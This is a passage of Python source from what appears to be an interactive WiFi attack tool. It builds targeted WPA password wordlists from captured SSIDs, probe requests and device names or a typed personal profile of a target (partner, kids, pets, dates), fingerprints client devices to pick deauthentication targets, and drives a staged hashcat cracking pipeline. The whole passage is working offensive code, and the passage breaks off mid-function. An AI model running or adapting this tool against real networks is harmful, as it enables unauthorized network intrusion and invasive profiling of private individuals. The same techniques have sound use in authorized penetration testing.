            for n in core_digits:
                if not add(c + n):
                    return out
            for s in sym_pool[:3]:
                if not add(c + s):
                    return out
    # Tier 4 — leetspeak of each word, optionally decorated.
    if opts["leet"]:
        for w in words:
            for v in _leet_variants(w):
                if not add(v):
                    return out
                for s in sym_pool[:4]:
                    if not add(v + s):
                        return out
                for n in core_digits[:4]:
                    if not add(v + n):
                        return out
    # Tier 5 — number/symbol *prefixes* and reversed words.
    if opts["prefix"]:
        for b in bases:
            for n in list(digits) + NUM_TAILS[:6]:
                if not add(n + b):
                    return out
            for s in sym_pool[:3]:
                if not add(s + b):
                    return out
    if opts["reverse"]:
        for w in words:
            if not add(w.lower()[::-1]):
                return out
    # Tier 6 — pure-number keys (a date or phone number on its own, doubled).
    for n in digits:
        if not add(n):
            return out
        if not add(n + n):
            return out
    return out


def _save_forge(workdir, lines):
    """Write the generated list and hand ownership back if running under sudo."""
    path = os.path.join(workdir, f"forge_{datetime.now():%Y%m%d_%H%M%S}.txt")
    with open(path, "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    user = os.environ.get("SUDO_USER")
    if user and shutil.which("chown"):
        run(["chown", f"{user}:{user}", path])
    return path


def _wifi_intel_harvest(state):
    """WiFi-native OSINT for a targeted wordlist — NO internet, NO typing. Mines
    everything the airwaves and your own captures already revealed:

      • SSIDs on the map (live + recalled)   — the network names themselves;
      • probe-request SSIDs (client PNL)      — networks devices are hunting for,
        pulled from airodump 'Probed ESSIDs' columns and the beacon-SSID log;
      • WPS device data from beacons          — device name / model / manufacturer
        (hcxpcapngtool / the _beacon_ssids log), prime passphrase seed material.

    Everything comes from files already in the workdir — zero transmission. Tokens
    are split on non-alphanumerics so 'Jakes iPhone' → jakes, iphone. Returns
    (words, years)."""
    words, years = [], []

    def feed(s):
        for t in re.findall(r"[A-Za-z][A-Za-z0-9''\-]{2,}", s or ""):
            words.append(t)
        years.extend(re.findall(r"\b(?:19\d\d|20\d\d)\b", s or ""))

    # 1. SSIDs from the current map (includes disk-recalled BSSIDs).
    for a in state.get("aps", []):
        feed(a.get("essid"))

    wd = state.get("workdir") or "."
    # 2. Probed-ESSID columns across every airodump CSV on disk + any client SSID.
    try:
        csvs = sorted(glob.glob(os.path.join(wd, "*.csv")),
                      key=os.path.getmtime, reverse=True)[:400]
    except OSError:
        csvs = []
    for c in csvs:
        try:
            with open(c, encoding="utf-8", errors="ignore") as fh:
                text = fh.read()
        except OSError:
            continue
        sta = text.split("Station MAC,", 1)
        if len(sta) == 2:
            for line in sta[1].splitlines():
                cols = [x.strip() for x in line.split(",")]
                if len(cols) >= 7 and cols[6]:          # Probed ESSIDs column
                    feed(cols[6])
        # AP ESSIDs too (covers CSVs for BSSIDs not on the live map).
        for line in sta[0].splitlines():
            cols = [x.strip() for x in line.split(",")]
            if len(cols) >= 14 and not line.startswith("BSSID"):
                feed(_airodump_essid(line, cols))

    # 3. Beacon-SSID log + WPS device fields (manufacturer/model/device name)
    #    harvested from kismet netxml (device names people set, e.g. a surname).
    for bs in glob.glob(os.path.join(wd, "*_beacon_ssids.txt")):
        try:
            with open(bs, encoding="utf-8", errors="ignore") as fh:
                for ln in fh:
                    feed(ln)
        except OSError:
            pass
    for nx in sorted(glob.glob(os.path.join(wd, "*.netxml")),
                     key=os.path.getmtime, reverse=True)[:200]:
        try:
            with open(nx, encoding="utf-8", errors="ignore") as fh:
                blob = fh.read()
        except OSError:
            continue
        for tagn in ("manuf", "model", "device", "name", "essid"):
            for m in re.findall(rf"<{tagn}[^>]*>(.*?)</{tagn}>", blob, re.S | re.I):
                feed(_htmlmod.unescape(m))

    # Dedupe, drop noise tokens that never help (generic radio/vendor words).
    stop = {"wifi", "wlan", "network", "wireless", "default", "guest", "setup",
            "hidden", "android", "iphone", "ipad", "samsung", "galaxy", "linksys"}
    words = [w for w in dict.fromkeys(words) if w.lower() not in stop]
    years = list(dict.fromkeys(years))
    return words, years


def do_forge(state):
    """Interactively build a targeted wordlist from a target profile."""
    _clear_screen()
    _top()
    _row(f"{NEON_PINK}{BOLD}⚒ WORDLIST FORGE{RESET}",
         f"{GHOST}profile → passphrases{RESET}")
    _sep()
    _row(f"{GHOST}build a targeted list from what you know about the target{RESET}")
    _bot()

    def _words(prompt):
        return [p.strip() for p in ask(prompt, default="").split(",")
                if p.strip()]

    # Source: auto-harvest from WiFi intel already captured, or type what you know.
    print(f"\n  {NEON_CYAN}source{RESET}   {BOLD}1{RESET} WiFi intel "
          f"{GHOST}(auto — SSIDs, probe lists, device names from your captures){RESET}"
          f"\n           {BOLD}2{RESET} manual profile {GHOST}(type what you know){RESET}")
    src = ask_int("source", 1, 2, default=1)
    words, dates, numbers = [], [], []
    years = []
    if src == 1:
        info("harvesting WiFi intel from the map + on-disk captures "
             "(no transmission) …")
        words, years = _wifi_intel_harvest(state)
        if not words:
            warn("no WiFi intel yet — scan/capture first, or use manual (2)")
            if ask("switch to manual entry now? [Y/n]",
                   default="y").lower().startswith("y"):
                src = 2
            else:
                ask("press Enter to return to the panel", default="")
                return
        else:
            ok(f"harvested {BOLD}{len(words)}{RESET} seed word(s), "
               f"{len(years)} year(s) {GHOST}(from the air — zero TX){RESET}")
            sample = ", ".join(words[:12]) + (" …" if len(words) > 12 else "")
            print(f"  {GHOST}seeds: {sample}{RESET}")
            extra = _words("add any known words (names/pets/etc, comma-sep, "
                           "blank to skip)")
            words = list(dict.fromkeys(words + extra))
    if src == 2:
        print(f"\n  {GHOST}Answer what you can — every field is optional. "
              f"Separate multiple values with commas.{RESET}\n")
        for field in (
            "1. first & middle name(s)",
            "2. last name / surname / maiden name",
            "3. nickname(s) / gamertag / username(s)",
            "4. partner / spouse name (+ their nickname)",
            "5. kid(s) name(s)",
            "6. pet(s) name(s)",
            "7. close friend / family / ex name(s)",
            "8. favorite team / band / artist / movie",
            "9. company / employer / school",
            "10. city / street / hometown / country",
            "11. anything they love (dragon, ninja, harley, weed…)",
        ):
            words += _words(field)
        words = list(dict.fromkeys(w for w in words if w))
        years = _words("12. birth / wedding / graduation year(s)  e.g. 1994")
        dates = _words("13. key dates  DDMM or DDMMYYYY  e.g. 0311 / 03111994")
        numbers = _words("14. lucky / house / phone-end numbers  e.g. 7, 42")

    if not words and not (years or dates or numbers):
        warn("nothing to build from — scan/capture for intel, or enter details")
        ask("press Enter to return to the panel", default="")
        return

    print(f"\n  {NEON_CYAN}complexity{RESET}   "
          f"{BOLD}1{RESET} lite   {BOLD}2{RESET} normal   "
          f"{BOLD}3{RESET} aggressive")
    print(f"  {GHOST}higher = leetspeak, word-combining & bigger list{RESET}")
    level = ask_int("complexity", 1, 3, default=2)

    opts = {
        "cap": {1: 50_000, 2: 500_000, 3: 5_000_000}[level],
        "minlen": ask_int("min length (WPA needs 8, 8-63)", 8, 63, default=8),
        "maxlen": ask_int("max length (8-63)", 8, 63, default=32),
        "suffixes": True,
        "leet": level >= 2,
        "combine": level >= 2,
        "prefix": level >= 3,
        "reverse": level >= 3,
    }
    auto_year = None
    if level >= 3 and ask("also append every year 1970–2026? [y/N]",
                          default="n").lower().startswith("y"):
        auto_year = (1970, 2026)

    digits = _digit_tokens(years, dates, numbers, auto_year)

    print()
    info("forging candidate passphrases …")
    if words:
        sample = ", ".join(words[:8]) + (" …" if len(words) > 8 else "")
        print(f"  {GHOST}base tokens: {sample}{RESET}")
    # Already ordered best-first by the forge; keep that order on disk so the
    # cracker tries the most likely passphrases first.
    ordered = forge_wordlist(words, digits, opts)
    if not ordered:
        warn("no candidates in that length range — loosen min/max length")
        ask("press Enter to return to the panel", default="")
        return

    path = _save_forge(state["workdir"], ordered)
    hit_cap = len(ordered) >= opts["cap"]
    ok(f"generated {BOLD}{len(ordered):,}{RESET} candidate(s)"
       f"{' (hit the cap — raise complexity for more)' if hit_cap else ''}")
    ok(f"saved → {BOLD}{path}{RESET}")
    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}TOP CANDIDATES{RESET} "
          f"{GHOST}(tried first){RESET}")
    for w in ordered[:14]:
        print(f"    {NEON_PURPLE}{w}{RESET}")

    if ask("\ncrack a capture with this list now? [y/N]",
           default="n").lower().startswith("y"):
        cap = pick_capture(state["workdir"])
        if cap:
            _run_crack(state, cap, [path])
    ask("press Enter to return to the panel", default="")


# ─── smart crack engine: GPU, rules, masks, staged pipeline ──────────────────
# The fastest route to a WPA key isn't one giant wordlist — it's trying the
# cheap, high-probability attacks first and bailing the instant one lands:
#   profile list → profile×rules → top wordlist → digit masks → wordlist×rules.
# hashcat's potfile means anything cracked once is remembered, so re-runs skip
# straight past it.

RULE_DIRS = [
    "/usr/share/hashcat/rules",
    "/usr/share/doc/hashcat/rules",
    "/usr/local/share/hashcat/rules",
    "/opt/hashcat/rules",
]
# strongest-but-still-fast first
PREFERRED_RULES = ["best64.rule", "OneRuleToRuleThemAll.rule",
                   "rockyou-30000.rule", "T0XlC.rule", "dive.rule"]

# A compact, high-yield fallback rule set written to the workdir when none of
# hashcat's own rule files are installed. Covers the mutations people actually
# apply to a base word: case, reversal, digit/year/symbol tails, light leet.
BUNDLED_RULES = """:
l
u
c
C
t
r
d
$1
$2
$7
$9
$0$1
$1$2$3
$1$2$3$4
$0$0
$6$9
$2$0$2$4
$2$0$2$5
$2$0$2$6
$!
$1$!
$@
$#
$.
$_
c$1
c$2
c$1$2$3
c$!
c$1$2$3$!
^1
so0
sa@
se3
si1
ss$
sa@se3
so0ss$
c so0
c se3
"""


def _ensure_bundled_rules(workdir):
    """Write (once) and return the bundled fallback rule file."""
    path = os.path.join(workdir, "lancut_rules.rule")
    if not os.path.exists(path):
        try:
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(BUNDLED_RULES)
            user = os.environ.get("SUDO_USER")
            if user and shutil.which("chown"):
                run(["chown", f"{user}:{user}", path])
        except OSError:
            return None
    return path


def find_rule_files(workdir):
    """Installed hashcat rule files (priority order), else the bundled one."""
    found = []
    for name in PREFERRED_RULES:
        for d in RULE_DIRS:
            p = os.path.join(d, name)
            if os.path.exists(p):
                found.append(p)
                break
    if not found:
        bundled = _ensure_bundled_rules(workdir)
        if bundled:
            found.append(bundled)
    return found


# ─── OUI / vendor lookup (for vendor-default key masks) ──────────────────────
OUI_FILES = [
    "/usr/share/wireshark/manuf",
    "/usr/share/nmap/nmap-mac-prefixes",
    "/usr/share/hwdata/oui.txt",
    "/usr/share/ieee-data/oui.txt",
    "/var/lib/ieee-data/oui.txt",
]
_OUI_CACHE = None


def _parse_oui_line(line):
    """Return (6-hex OUI, vendor) from one line of any common OUI db, or None."""
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    # IEEE oui.txt first (its "(hex)" marker would be mistaken for a vendor
    # name by the generic pattern below): "AA-BB-CC   (hex)   Vendor"
    m = re.match(r"^([0-9A-Fa-f]{2}-[0-9A-Fa-f]{2}-[0-9A-Fa-f]{2})\s+\(hex\)\s+"
                 r"(.+)$", line)
    if m:
        return re.sub("-", "", m.group(1)).upper(), m.group(2).strip()
    # wireshark manuf / generic: "AA:BB:CC[:..]  Vendor"
    m = re.match(r"^([0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2}[:-][0-9A-Fa-f]{2})\s+(.+)$",
                 line)
    if m:
        oui = re.sub(r"[:-]", "", m.group(1)).upper()
        vendor = m.group(2).split("#")[0].replace("\t", " ").strip()
        return oui, vendor
    # nmap-mac-prefixes: "AABBCC Vendor"
    m = re.match(r"^([0-9A-Fa-f]{6})\s+(.+)$", line)
    if m:
        return m.group(1).upper(), m.group(2).strip()
    return None


def _load_oui():
    global _OUI_CACHE
    if _OUI_CACHE is not None:
        return _OUI_CACHE
    table = {}
    for f in OUI_FILES:
        if not os.path.exists(f):
            continue
        try:
            with open(f, encoding="utf-8", errors="ignore") as fh:
                for line in fh:
                    parsed = _parse_oui_line(line)
                    if parsed:
                        table.setdefault(parsed[0], parsed[1])
        except OSError:
            continue
        if table:
            break
    _OUI_CACHE = table
    return table


def oui_vendor(bssid):
    """Best-effort manufacturer name for a BSSID/MAC (empty if unknown)."""
    oui = re.sub(r"[^0-9A-Fa-f]", "", bssid or "")[:6].upper()
    return _load_oui().get(oui, "")


# Router/ONT BUILDERS with a well-sourced, publicly-documented factory-default
# WPA-key FORMAT (never a claimed key — just a shape: digit count or hex width).
# Deliberately small and conservative, same bar as the WPS known_pins.db: only
# builders where the default-key SHAPE is widely documented pentesting
# knowledge. Modern Netgear/ASUS/TP-Link/D-Link random alnum defaults are NOT
# formulaic (same reason Arcadyan WPS PINs were never added) and stay out.
_VENDOR_KEY_FORMAT = {
    "huawei": ("digits8", None),
    "zte": ("digits8", None),
    "sagemcom": ("digits8", None),
    "technicolor": ("hex10", None),
    "thomson": ("hex10", None),
    "pirelli": ("hex10", None),
    "alcatel": ("hex10", None),
}


def _vendor_mask_hint(vendor):
    """(kind, extra) for a vendor string matching `_VENDOR_KEY_FORMAT`, else
    None. Used only to REORDER which default-key mask tries first for that
    target — every other mask still runs after it, for every target."""
    v = (vendor or "").lower()
    for key, fmt in _VENDOR_KEY_FORMAT.items():
        if key in v:
            return fmt
    return None


# Rough device CLASS from the OUI vendor — enough to tell a phone from a laptop
# from an IoT gadget at a glance when choosing which client to deauth (a laptop
# reconnects fast → quick handshake; an always-on IoT device is a reliable
# target). Heuristic — an OUI can't name an exact model — so labels stay hedged.
_DEVICE_HINTS = [
    (("apple",), "Apple (iPhone/Mac)"),
    (("samsung",), "Samsung (phone/TV)"),
    (("google", "nest"), "Google/Nest"),
    (("amazon", "amazon tech"), "Amazon (Echo/Fire)"),
    (("espressif",), "ESP IoT (ESP32/8266)"),
    (("raspberry",), "Raspberry Pi"),
    (("intel", "qualcomm", "broadcom", "liteon", "azurewave", "foxconn",
      "rivet", "dell"), "PC / laptop WiFi"),
    (("microsoft",), "Microsoft (Xbox/Surface)"),
    (("sonos", "roku", "lg electron", "sony", "vizio", "nintendo"),
     "media / console"),
    (("xiaomi", "huawei", "oneplus", "oppo", "vivo", "motorola", "nothing"),
     "phone"),
    (("ring", "wyze", "tuya", "tp-link", "sonoff", "ubiquiti", "shelly",
      "ecobee", "honeywell"), "IoT / smart-home"),
    (("tesla",), "Tesla"),
]


def mac_is_random(mac):
    """True if a MAC is locally-administered (bit 0x02 of the first octet) — the
    hallmark of a modern phone's per-network randomized (private) address."""
    hexmac = re.sub(r"[^0-9A-Fa-f]", "", mac or "")
    if len(hexmac) < 2:
        return False
    try:
        return bool(int(hexmac[:2], 16) & 0x02)
    except ValueError:
        return False


def device_class(mac, vendor=None):
    """Best-effort device TYPE for a client MAC (phone / laptop / IoT / …).
    OUI-based heuristic, hedged; "" when nothing matches. A randomized
    (locally-administered) MAC is reported as such — its OUI is meaningless."""
    if mac_is_random(mac):
        return "randomized MAC (phone/privacy)"
    v = (vendor or oui_vendor(mac) or "").lower()
    if not v:
        return ""
    for keys, label in _DEVICE_HINTS:
        if any(k in v for k in keys):
            return label
    return ""


def fingerprint_client(station):
    """(vendor, device_class) for a station dict or bare MAC — either may be "".
    Pure, no side effects: used by the client picker and the report."""
    mac = station.get("mac", "") if isinstance(station, dict) else (station or "")
    vendor = oui_vendor(mac)
    return (vendor, device_class(mac, vendor))


def _read_hc_meta(hc):
    """Pull (bssid, essid) from the first line of a 22000 hash file."""
    try:
        with open(hc, encoding="utf-8", errors="ignore") as fh:
            line = fh.readline().strip()
    except OSError:
        return ("", "")
    parts = line.split("*")
    bssid = essid = ""
    if len(parts) > 5:
        mac = parts[3]
        if len(mac) == 12:
            bssid = ":".join(mac[i:i + 2] for i in range(0, 12, 2))
        try:
            essid = bytes.fromhex(parts[5]).decode("utf-8", "replace")
        except ValueError:
            essid = ""
    return (bssid, essid)


def _cap_essid(cap):
    """Best-effort ESSID for a RAW capture (for name-derived guessing on the
    hashcat-less fallback). Our captures are named <essid>_<bssid6>_<timestamp>,
    so recover the SSID from the filename slug; "" if the name doesn't match
    (e.g. an imported capture) — the stage is simply skipped then."""
    base = os.path.basename(cap or "")
    m = re.match(r"(.+?)_[0-9A-Fa-f]{6}_\d{6,}", base)
    return m.group(1).replace("-", " ").strip() if m else ""


def detect_gpu():
    """Return (has_gpu, description). True/False/None (None = couldn't tell).

    Parses `hashcat -I`. The CUDA / HIP / Metal backends list GPUs WITHOUT a
    `Type:` line (those backends are GPU-only), so a device under them is a GPU
    by definition — only the OpenCL backend's `Type:` distinguishes CPU vs GPU.
    """
    if shutil.which("hashcat") is None:
        return (None, "")
    try:
        out = capture(["hashcat", "-I"])
    except Exception:  # noqa: BLE001
        return (None, "")
    if not out:
        return (None, "")
    gpus = []
    backend, name, typ = None, None, None

    def commit():
        if not name:
            return
        if backend in ("CUDA", "HIP", "Metal"):
            gpus.append(name)                 # these backends are GPU-only
        elif typ and "GPU" in typ.upper():    # OpenCL: trust the Type line
            gpus.append(name)

    for line in out.splitlines():
        s = line.strip()
        mb = re.match(r"(CUDA|HIP|OpenCL|Metal)\s+Info", s)
        if mb:
            commit()
            backend, name, typ = mb.group(1), None, None
        elif s.startswith("Backend Device ID") or s.startswith("Device ID"):
            commit()
            name, typ = None, None
        elif s.startswith("Name"):
            name = s.split(":", 1)[-1].strip()
        elif s.startswith("Type"):
            typ = s.split(":", 1)[-1].strip()
    commit()

    gpus = list(dict.fromkeys(gpus))
    if gpus:
        return (True, ", ".join(gpus))
    return (False, "CPU only")


# ─── crack intelligence: real device speed, keyspace + honest ETA ────────────
def hc_device_desc(state):
    """One honest line naming the crack engine actually in use (from detect_gpu)."""
    gpu, gdesc = state.get("gpu", (None, "")) if state else (None, "")
    if gpu is True:
        return f"GPU · {gdesc}"
    if gpu is False:
        return "CPU only (no GPU backend)"
    return "hashcat (engine unverified)"


def hc_speed(state):
    """Measured WPA (m22000) crack speed in H/s on THIS box, benchmarked ONCE with
    `hashcat -b` and cached in state. A real number straight from hashcat — used
    only to turn a stage's keyspace into an honest ETA, never to claim a result.
    None if hashcat is absent or the benchmark can't be read (then no ETA is shown
    rather than a guessed one)."""
    if state is None:
        return None
    if "_hc_speed" in state:
        return state["_hc_speed"]
    spd = None
    if shutil.which("hashcat"):
        info("benchmarking crack speed once (hashcat -b, a few seconds) …")
        out = capture(["hashcat", "-b", "-m", "22000", "--machine-readable",
                       "--backend-ignore-opencl", "--quiet"], timeout=180)
        total = 0
        for line in out.splitlines():
            parts = line.strip().split(":")
            # DEVICE:HASHMODE:…:SPEED  — sum the real per-device H/s
            if len(parts) >= 6 and parts[1] == "22000":
                try:
                    total += int(float(parts[-1]))
                except ValueError:
                    pass
        spd = total or None
    state["_hc_speed"] = spd
    return spd


_HC_CHARSET = {"d": 10, "l": 26, "u": 26, "s": 33, "a": 95, "b": 256, "h": 16,
               "H": 16}


def _expand_cset(spec):
    """Size of a hashcat custom-charset spec (e.g. '?dABCDEF' → 10+6 = 16)."""
    size, j = 0, 0
    while j < len(spec):
        if spec[j] == "?" and j + 1 < len(spec):
            size += _HC_CHARSET.get(spec[j + 1], 1)
            j += 2
        else:
            size += 1
            j += 1
    return max(1, size)


def _mask_keyspace(args):
    """Literal keyspace of a hashcat mask (-a 3) run, honouring -1/-2/-3/-4 custom
    charsets. Returns an int, or None if it can't be computed."""
    custom, mask, i = {}, None, 0
    while i < len(args):
        a = args[i]
        if a in ("-1", "-2", "-3", "-4") and i + 1 < len(args):
            custom[a[1]] = args[i + 1]
            i += 2
            continue
        if a.startswith("-"):
            i += 1
            continue
        mask = a                               # the lone positional = the mask
        i += 1
    if not mask:
        return None
    total, j = 1, 0
    while j < len(mask):
        if mask[j] == "?" and j + 1 < len(mask):
            c = mask[j + 1]
            sz = _expand_cset(custom[c]) if c in custom else _HC_CHARSET.get(c)
            if sz is None:
                return None
            total *= sz
            j += 2
        else:
            j += 1                             # a literal char — one option (×1)
    return total


_WL_LINES_CACHE = {}        # path → (size, mtime, line_count) — avoid re-counting


def _wordlist_lines(path):
    """Candidate count (line count) for a wordlist; None if unreadable.

    Counting a rockyou-class list (~14M lines / hundreds of MB) in pure Python is
    slow, and the crack-stage builder asks for it on EVERY pipeline build just to
    show an ETA. Memoize by (size, mtime): a given file is counted once, and only
    recounted if it changes on disk — so repeated cracks don't re-read gigabytes."""
    try:
        st = os.stat(path)
    except OSError:
        return None
    key = (st.st_size, st.st_mtime)
    hit = _WL_LINES_CACHE.get(path)
    if hit and hit[:2] == key:
        return hit[2]
    try:
        with open(path, "rb") as fh:
            n = sum(1 for _ in fh)
    except OSError:
        return None
    _WL_LINES_CACHE[path] = (st.st_size, st.st_mtime, n)
    return n


def _rule_count(path):
    """Active rules in a hashcat rule file (non-blank, non-comment)."""
    try:
        n = 0
        with open(path, encoding="utf-8", errors="ignore") as fh:
            for ln in fh:
                s = ln.strip()
                if s and not s.startswith("#"):
                    n += 1
        return max(1, n)
    except OSError:
        return 1


def _attack_keyspace(args):
    """Literal candidate count for a hashcat stage, computed deterministically from
    its OWN arguments (no guessing): wordlist lines (× rule count), mask product,
    or combinator left×right. Returns an int or None."""
    amode = args[args.index("-a") + 1] if "-a" in args else "0"
    positionals, rule, i = [], None, 0
    while i < len(args):
        a = args[i]
        if a == "-a":
            i += 2
            continue
        if a == "-r" and i + 1 < len(args):
            rule = args[i + 1]
            i += 2
            continue
        if a in ("-1", "-2", "-3", "-4") and i + 1 < len(args):
            i += 2
            continue
        if a.startswith("-"):
            i += 1
            continue
        positionals.append(a)
        i += 1
    if amode == "3":
        return _mask_keyspace(args)
    if amode == "1" and len(positionals) >= 2:
        a2, b2 = _wordlist_lines(positionals[0]), _wordlist_lines(positionals[1])
        return a2 * b2 if (a2 and b2) else None
    if positionals:                            # straight wordlist (-a 0)
        n = _wordlist_lines(positionals[0])
        if n is None:
            return None
        return n * _rule_count(rule) if rule else n
    return None


def _fmt_eta(seconds):
    """Human ETA from seconds: '<1s', '45s', '4m', '3h 10m', '28d', '412y'."""
    if seconds is None:
        return "?"
    s = int(seconds)
    if s < 1:
        return "<1s"
    if s < 60:
        return f"{s}s"
    if s < 3600:
        return f"{s // 60}m"
    if s < 86400:
        return f"{s // 3600}h {(s % 3600) // 60}m"
    if s < 86400 * 365:
        return f"{s // 86400}d"
    return f"{s // (86400 * 365)}y"


# hashcat aborts a run if the GPU reaches this edge temp (°C) — a real safety net
# for sustained WPA cracking on a hard-pinned card, straight from hashcat's own
# hwmon. Never fakes a temperature; it's hashcat's trigger, not ours.
_HC_TEMP_ABORT = "95"

# Hashcat "brain": a LOCAL server that remembers every candidate already tried so
# later runs SKIP it — a real speed-up across repeated crack-all passes. None when
# off; a dict{proc,host,port,password} when a verified server is up. We only ever
# pass brain-client flags when this is live (passing them with no server would
# break the crack), and we always tear the server down afterwards.
_BRAIN = None


def _brain_start(password="lancut", port=6863):
    """Spawn + verify a local hashcat brain server. Returns True only if it stayed
    up (older hashcat / no brain support → dies instantly → we return False and
    crack WITHOUT brain). Idempotent."""
    global _BRAIN
    if _BRAIN:
        return True
    if not shutil.which("hashcat"):
        return False
    try:
        proc = subprocess.Popen(
            ["hashcat", "--brain-server", "--brain-password", password,
             "--brain-port", str(port)],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True)
    except OSError:
        return False
    time.sleep(2)
    if proc.poll() is not None:            # exited already → unsupported/port busy
        return False
    _BRAIN = {"proc": proc, "host": "127.0.0.1", "port": port,
              "password": password}
    return True


def _brain_stop():
    """Tear down the brain server if we started one (leaves no stray process)."""
    global _BRAIN
    if _BRAIN:
        try:
            _stop(_BRAIN["proc"])
        except Exception:                  # noqa: BLE001
            pass
        _BRAIN = None


def gpu_temp():
    """Current GPU edge temperature in °C, read live from rocm-smi (AMD) or
    `sensors`. Returns a float or None (never a guess) — used for an honest
    on-screen temp during long cracks."""
    if shutil.which("rocm-smi"):
        m = re.search(r"Sensor edge\)\s*\(C\):\s*([\d.]+)",
                      capture(["rocm-smi", "-t"], timeout=10))
        if m:
            return float(m.group(1))
    if shutil.which("sensors"):
        m = re.search(r"\bedge:\s*\+?([\d.]+)", capture(["sensors"], timeout=10))
        if m:
            return float(m.group(1))
    return None


def _hc_stage_cmd(hc, args, session="lancut", workload="3"):
    """One place that builds every staged-hashcat command so they are all tuned and
    protected identically: GPU workload, a resumable --session (Crack Lab → 11), a
    thermal-abort safety net, and the live status line."""
    # --backend-ignore-opencl: this box cracks on the AMD HIP backend; skipping the
    # (absent) OpenCL platform kills the harmless "CL_PLATFORM_NOT_FOUND_KHR" noise.
    cmd = ["hashcat", "-m", "22000", "-w", workload, "--session", session,
           "--hwmon-temp-abort", _HC_TEMP_ABORT, "--backend-ignore-opencl",
           "--status", "--status-timer", "10"]
    # Brain client (only when a verified server is up): skips candidates already
    # tried in earlier runs — the repeat-pass speed-up. Never added without a server.
    if _BRAIN:
        cmd += ["--brain-client", "--brain-client-features", "3",
                "--brain-host", _BRAIN["host"], "--brain-port",
                str(_BRAIN["port"]), "--brain-password", _BRAIN["password"]]
    return [*cmd, hc, *args]


def _crack_session_name(prefix, hc):
    """Deterministic per-capture hashcat session name: the SAME capture always
    maps to the SAME session name (so Crack Lab → 11 / auto-resume resumes the
    right target, not whichever one last used a shared fixed name), and
    DIFFERENT captures never collide on one name."""
    h = hashlib.md5(os.path.abspath(hc).encode()).hexdigest()[:10]
    return f"{prefix}_{h}"


def _stage_progress_path(state, hc):
    h = hashlib.md5(os.path.abspath(hc).encode()).hexdigest()[:16]
    return os.path.join(state.get("workdir", "."), ".crack_progress", f"{h}.json")


def _load_stage_progress(state, hc):
    """Stage names already run to EXHAUSTION (no crack) for this exact capture in
    a prior smart_crack/_crack_hc run — so a re-run after an interruption skips
    the work it already finished instead of redoing it from stage 1."""
    try:
        with open(_stage_progress_path(state, hc)) as f:
            data = json.load(f)
        if isinstance(data, dict) and isinstance(data.get("completed"), list):
            return set(data["completed"])
    except Exception:
        pass
    return set()


def _save_stage_progress(state, hc, completed):
    try:
        p = _stage_progress_path(state, hc)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            json.dump({"completed": sorted(completed or []), "hc": os.path.abspath(hc),
                      "updated": datetime.now().isoformat(timespec="seconds")}, f)
    except (OSError, TypeError):
        pass


def _crack_progress_summary(state):
    """Per-capture crack EFFORT for the engagement report: how many pipeline
    stages have been run to exhaustion so far on each .hc22000, from the real
    .crack_progress records — not a claim about whether it's crackable."""
    out = []
    d = os.path.join(state.get("workdir", "."), ".crack_progress")
    for p in sorted(glob.glob(os.path.join(d, "*.json"))):
        try:
            with open(p) as f:
                data = json.load(f)
        except Exception:
            continue
        if not isinstance(data, dict):
            continue
        hc = data.get("hc", "")
        n = len(data.get("completed") or [])
        if hc and n:
            out.append((os.path.basename(hc), n, data.get("updated", "")))
    return out


def _hc_show(hc):
    """Return hashcat's cracked passwords for this hash (from the potfile).
    Bounded: a wedged hashcat --show (GPU driver wait) can't hang the pipeline,
    Results, or the batched-crack early-stop check that calls this each stage."""
    try:
        r = subprocess.run(["hashcat", "-m", "22000", "--show", hc],
                           capture_output=True, text=True, timeout=120)
    except subprocess.TimeoutExpired:
        return ""
    return r.stdout.strip()


def _latest_forge(workdir):
    """Most recently forged profile wordlist, if any."""
    fs = glob.glob(os.path.join(workdir, "forge_*.txt"))
    return max(fs, key=os.path.getmtime) if fs else None


def _gunzip_to(src, dst, timeout=1800):
    """Decompress src (.gz) → dst, VERIFIED. Returns True only if gunzip exited
    clean AND produced a non-empty file; on any failure it deletes the partial
    output and returns False. Without this a crashed/half gunzip would leave a
    truncated (or 0-byte) file that later runs reuse as if it were the full list
    — a silent, dishonest short crack. A reused good file (already present) is
    accepted without re-running."""
    if not src or not dst:
        return False
    if os.path.exists(dst) and os.path.getsize(dst) > 0:
        return True                                   # already decompressed
    try:
        with open(dst, "wb") as _out:                 # list-form: shell-safe
            rc = subprocess.run(["gunzip", "-c", src], stdout=_out,
                                stderr=subprocess.DEVNULL, timeout=timeout)
        if rc.returncode == 0 and os.path.getsize(dst) > 0:
            return True
    except (OSError, subprocess.SubprocessError):
        pass
    try:                                              # never leave a partial file
        os.remove(dst)
    except OSError:
        pass
    return False


def _decompress(state, p):
    """Return a usable path for a wordlist, decompressing a .gz into workdir.
    Returns None if the decompress failed (never a truncated/empty list)."""
    if not p:
        return None
    if p.endswith(".gz"):
        plain = os.path.join(state["workdir"], os.path.basename(p)[:-3])
        if not os.path.exists(plain):
            info(f"decompressing {os.path.basename(p)} ...")
        if _gunzip_to(p, plain):
            return plain
        warn(f"decompress failed: {os.path.basename(p)} (skipped)")
        return None
    return p


def _best_wordlist(state, ranked=None):
    """Highest-ranked SMALL list — the fast, high-probability first pass."""
    ranked = find_wordlists() if ranked is None else ranked
    for p, s in ranked:                 # prefer a compact, well-scored list
        if s <= 5_000_000 and _wordlist_score(p, s) > 0:
            return _decompress(state, p)
    return _decompress(state, ranked[0][0]) if ranked else None


def _big_wordlist(state, ranked=None):
    """Largest well-scored list (rockyou-class) — the deep, comprehensive pass."""
    ranked = find_wordlists() if ranked is None else ranked
    for p, s in ranked:                 # ranked best-first by WPA suitability
        if s > 5_000_000 and _wordlist_score(p, s) > -100:
            return _decompress(state, p)
    return None


# Suffixes/prefixes people most often bolt onto a network name to make its key.
_ESSID_SUFFIXES = [
    "", "1", "12", "123", "1234", "12345", "123456", "1234567", "12345678",
    "0", "00", "000", "00000000", "1111", "11111111", "2021", "2022", "2023",
    "2024", "2025", "2026", "007", "321", "69", "99", "!", "@", "#", "!1",
    "123!", "password", "pass", "wifi", "WiFi", "home", "admin", "guest",
    "network", "internet", "5g", "2g",
]
_ESSID_PREFIXES = ["", "my", "home"]


def essid_candidates(essid, cap=4000):
    """Passphrase guesses DERIVED FROM THE NETWORK NAME — the highest-yield
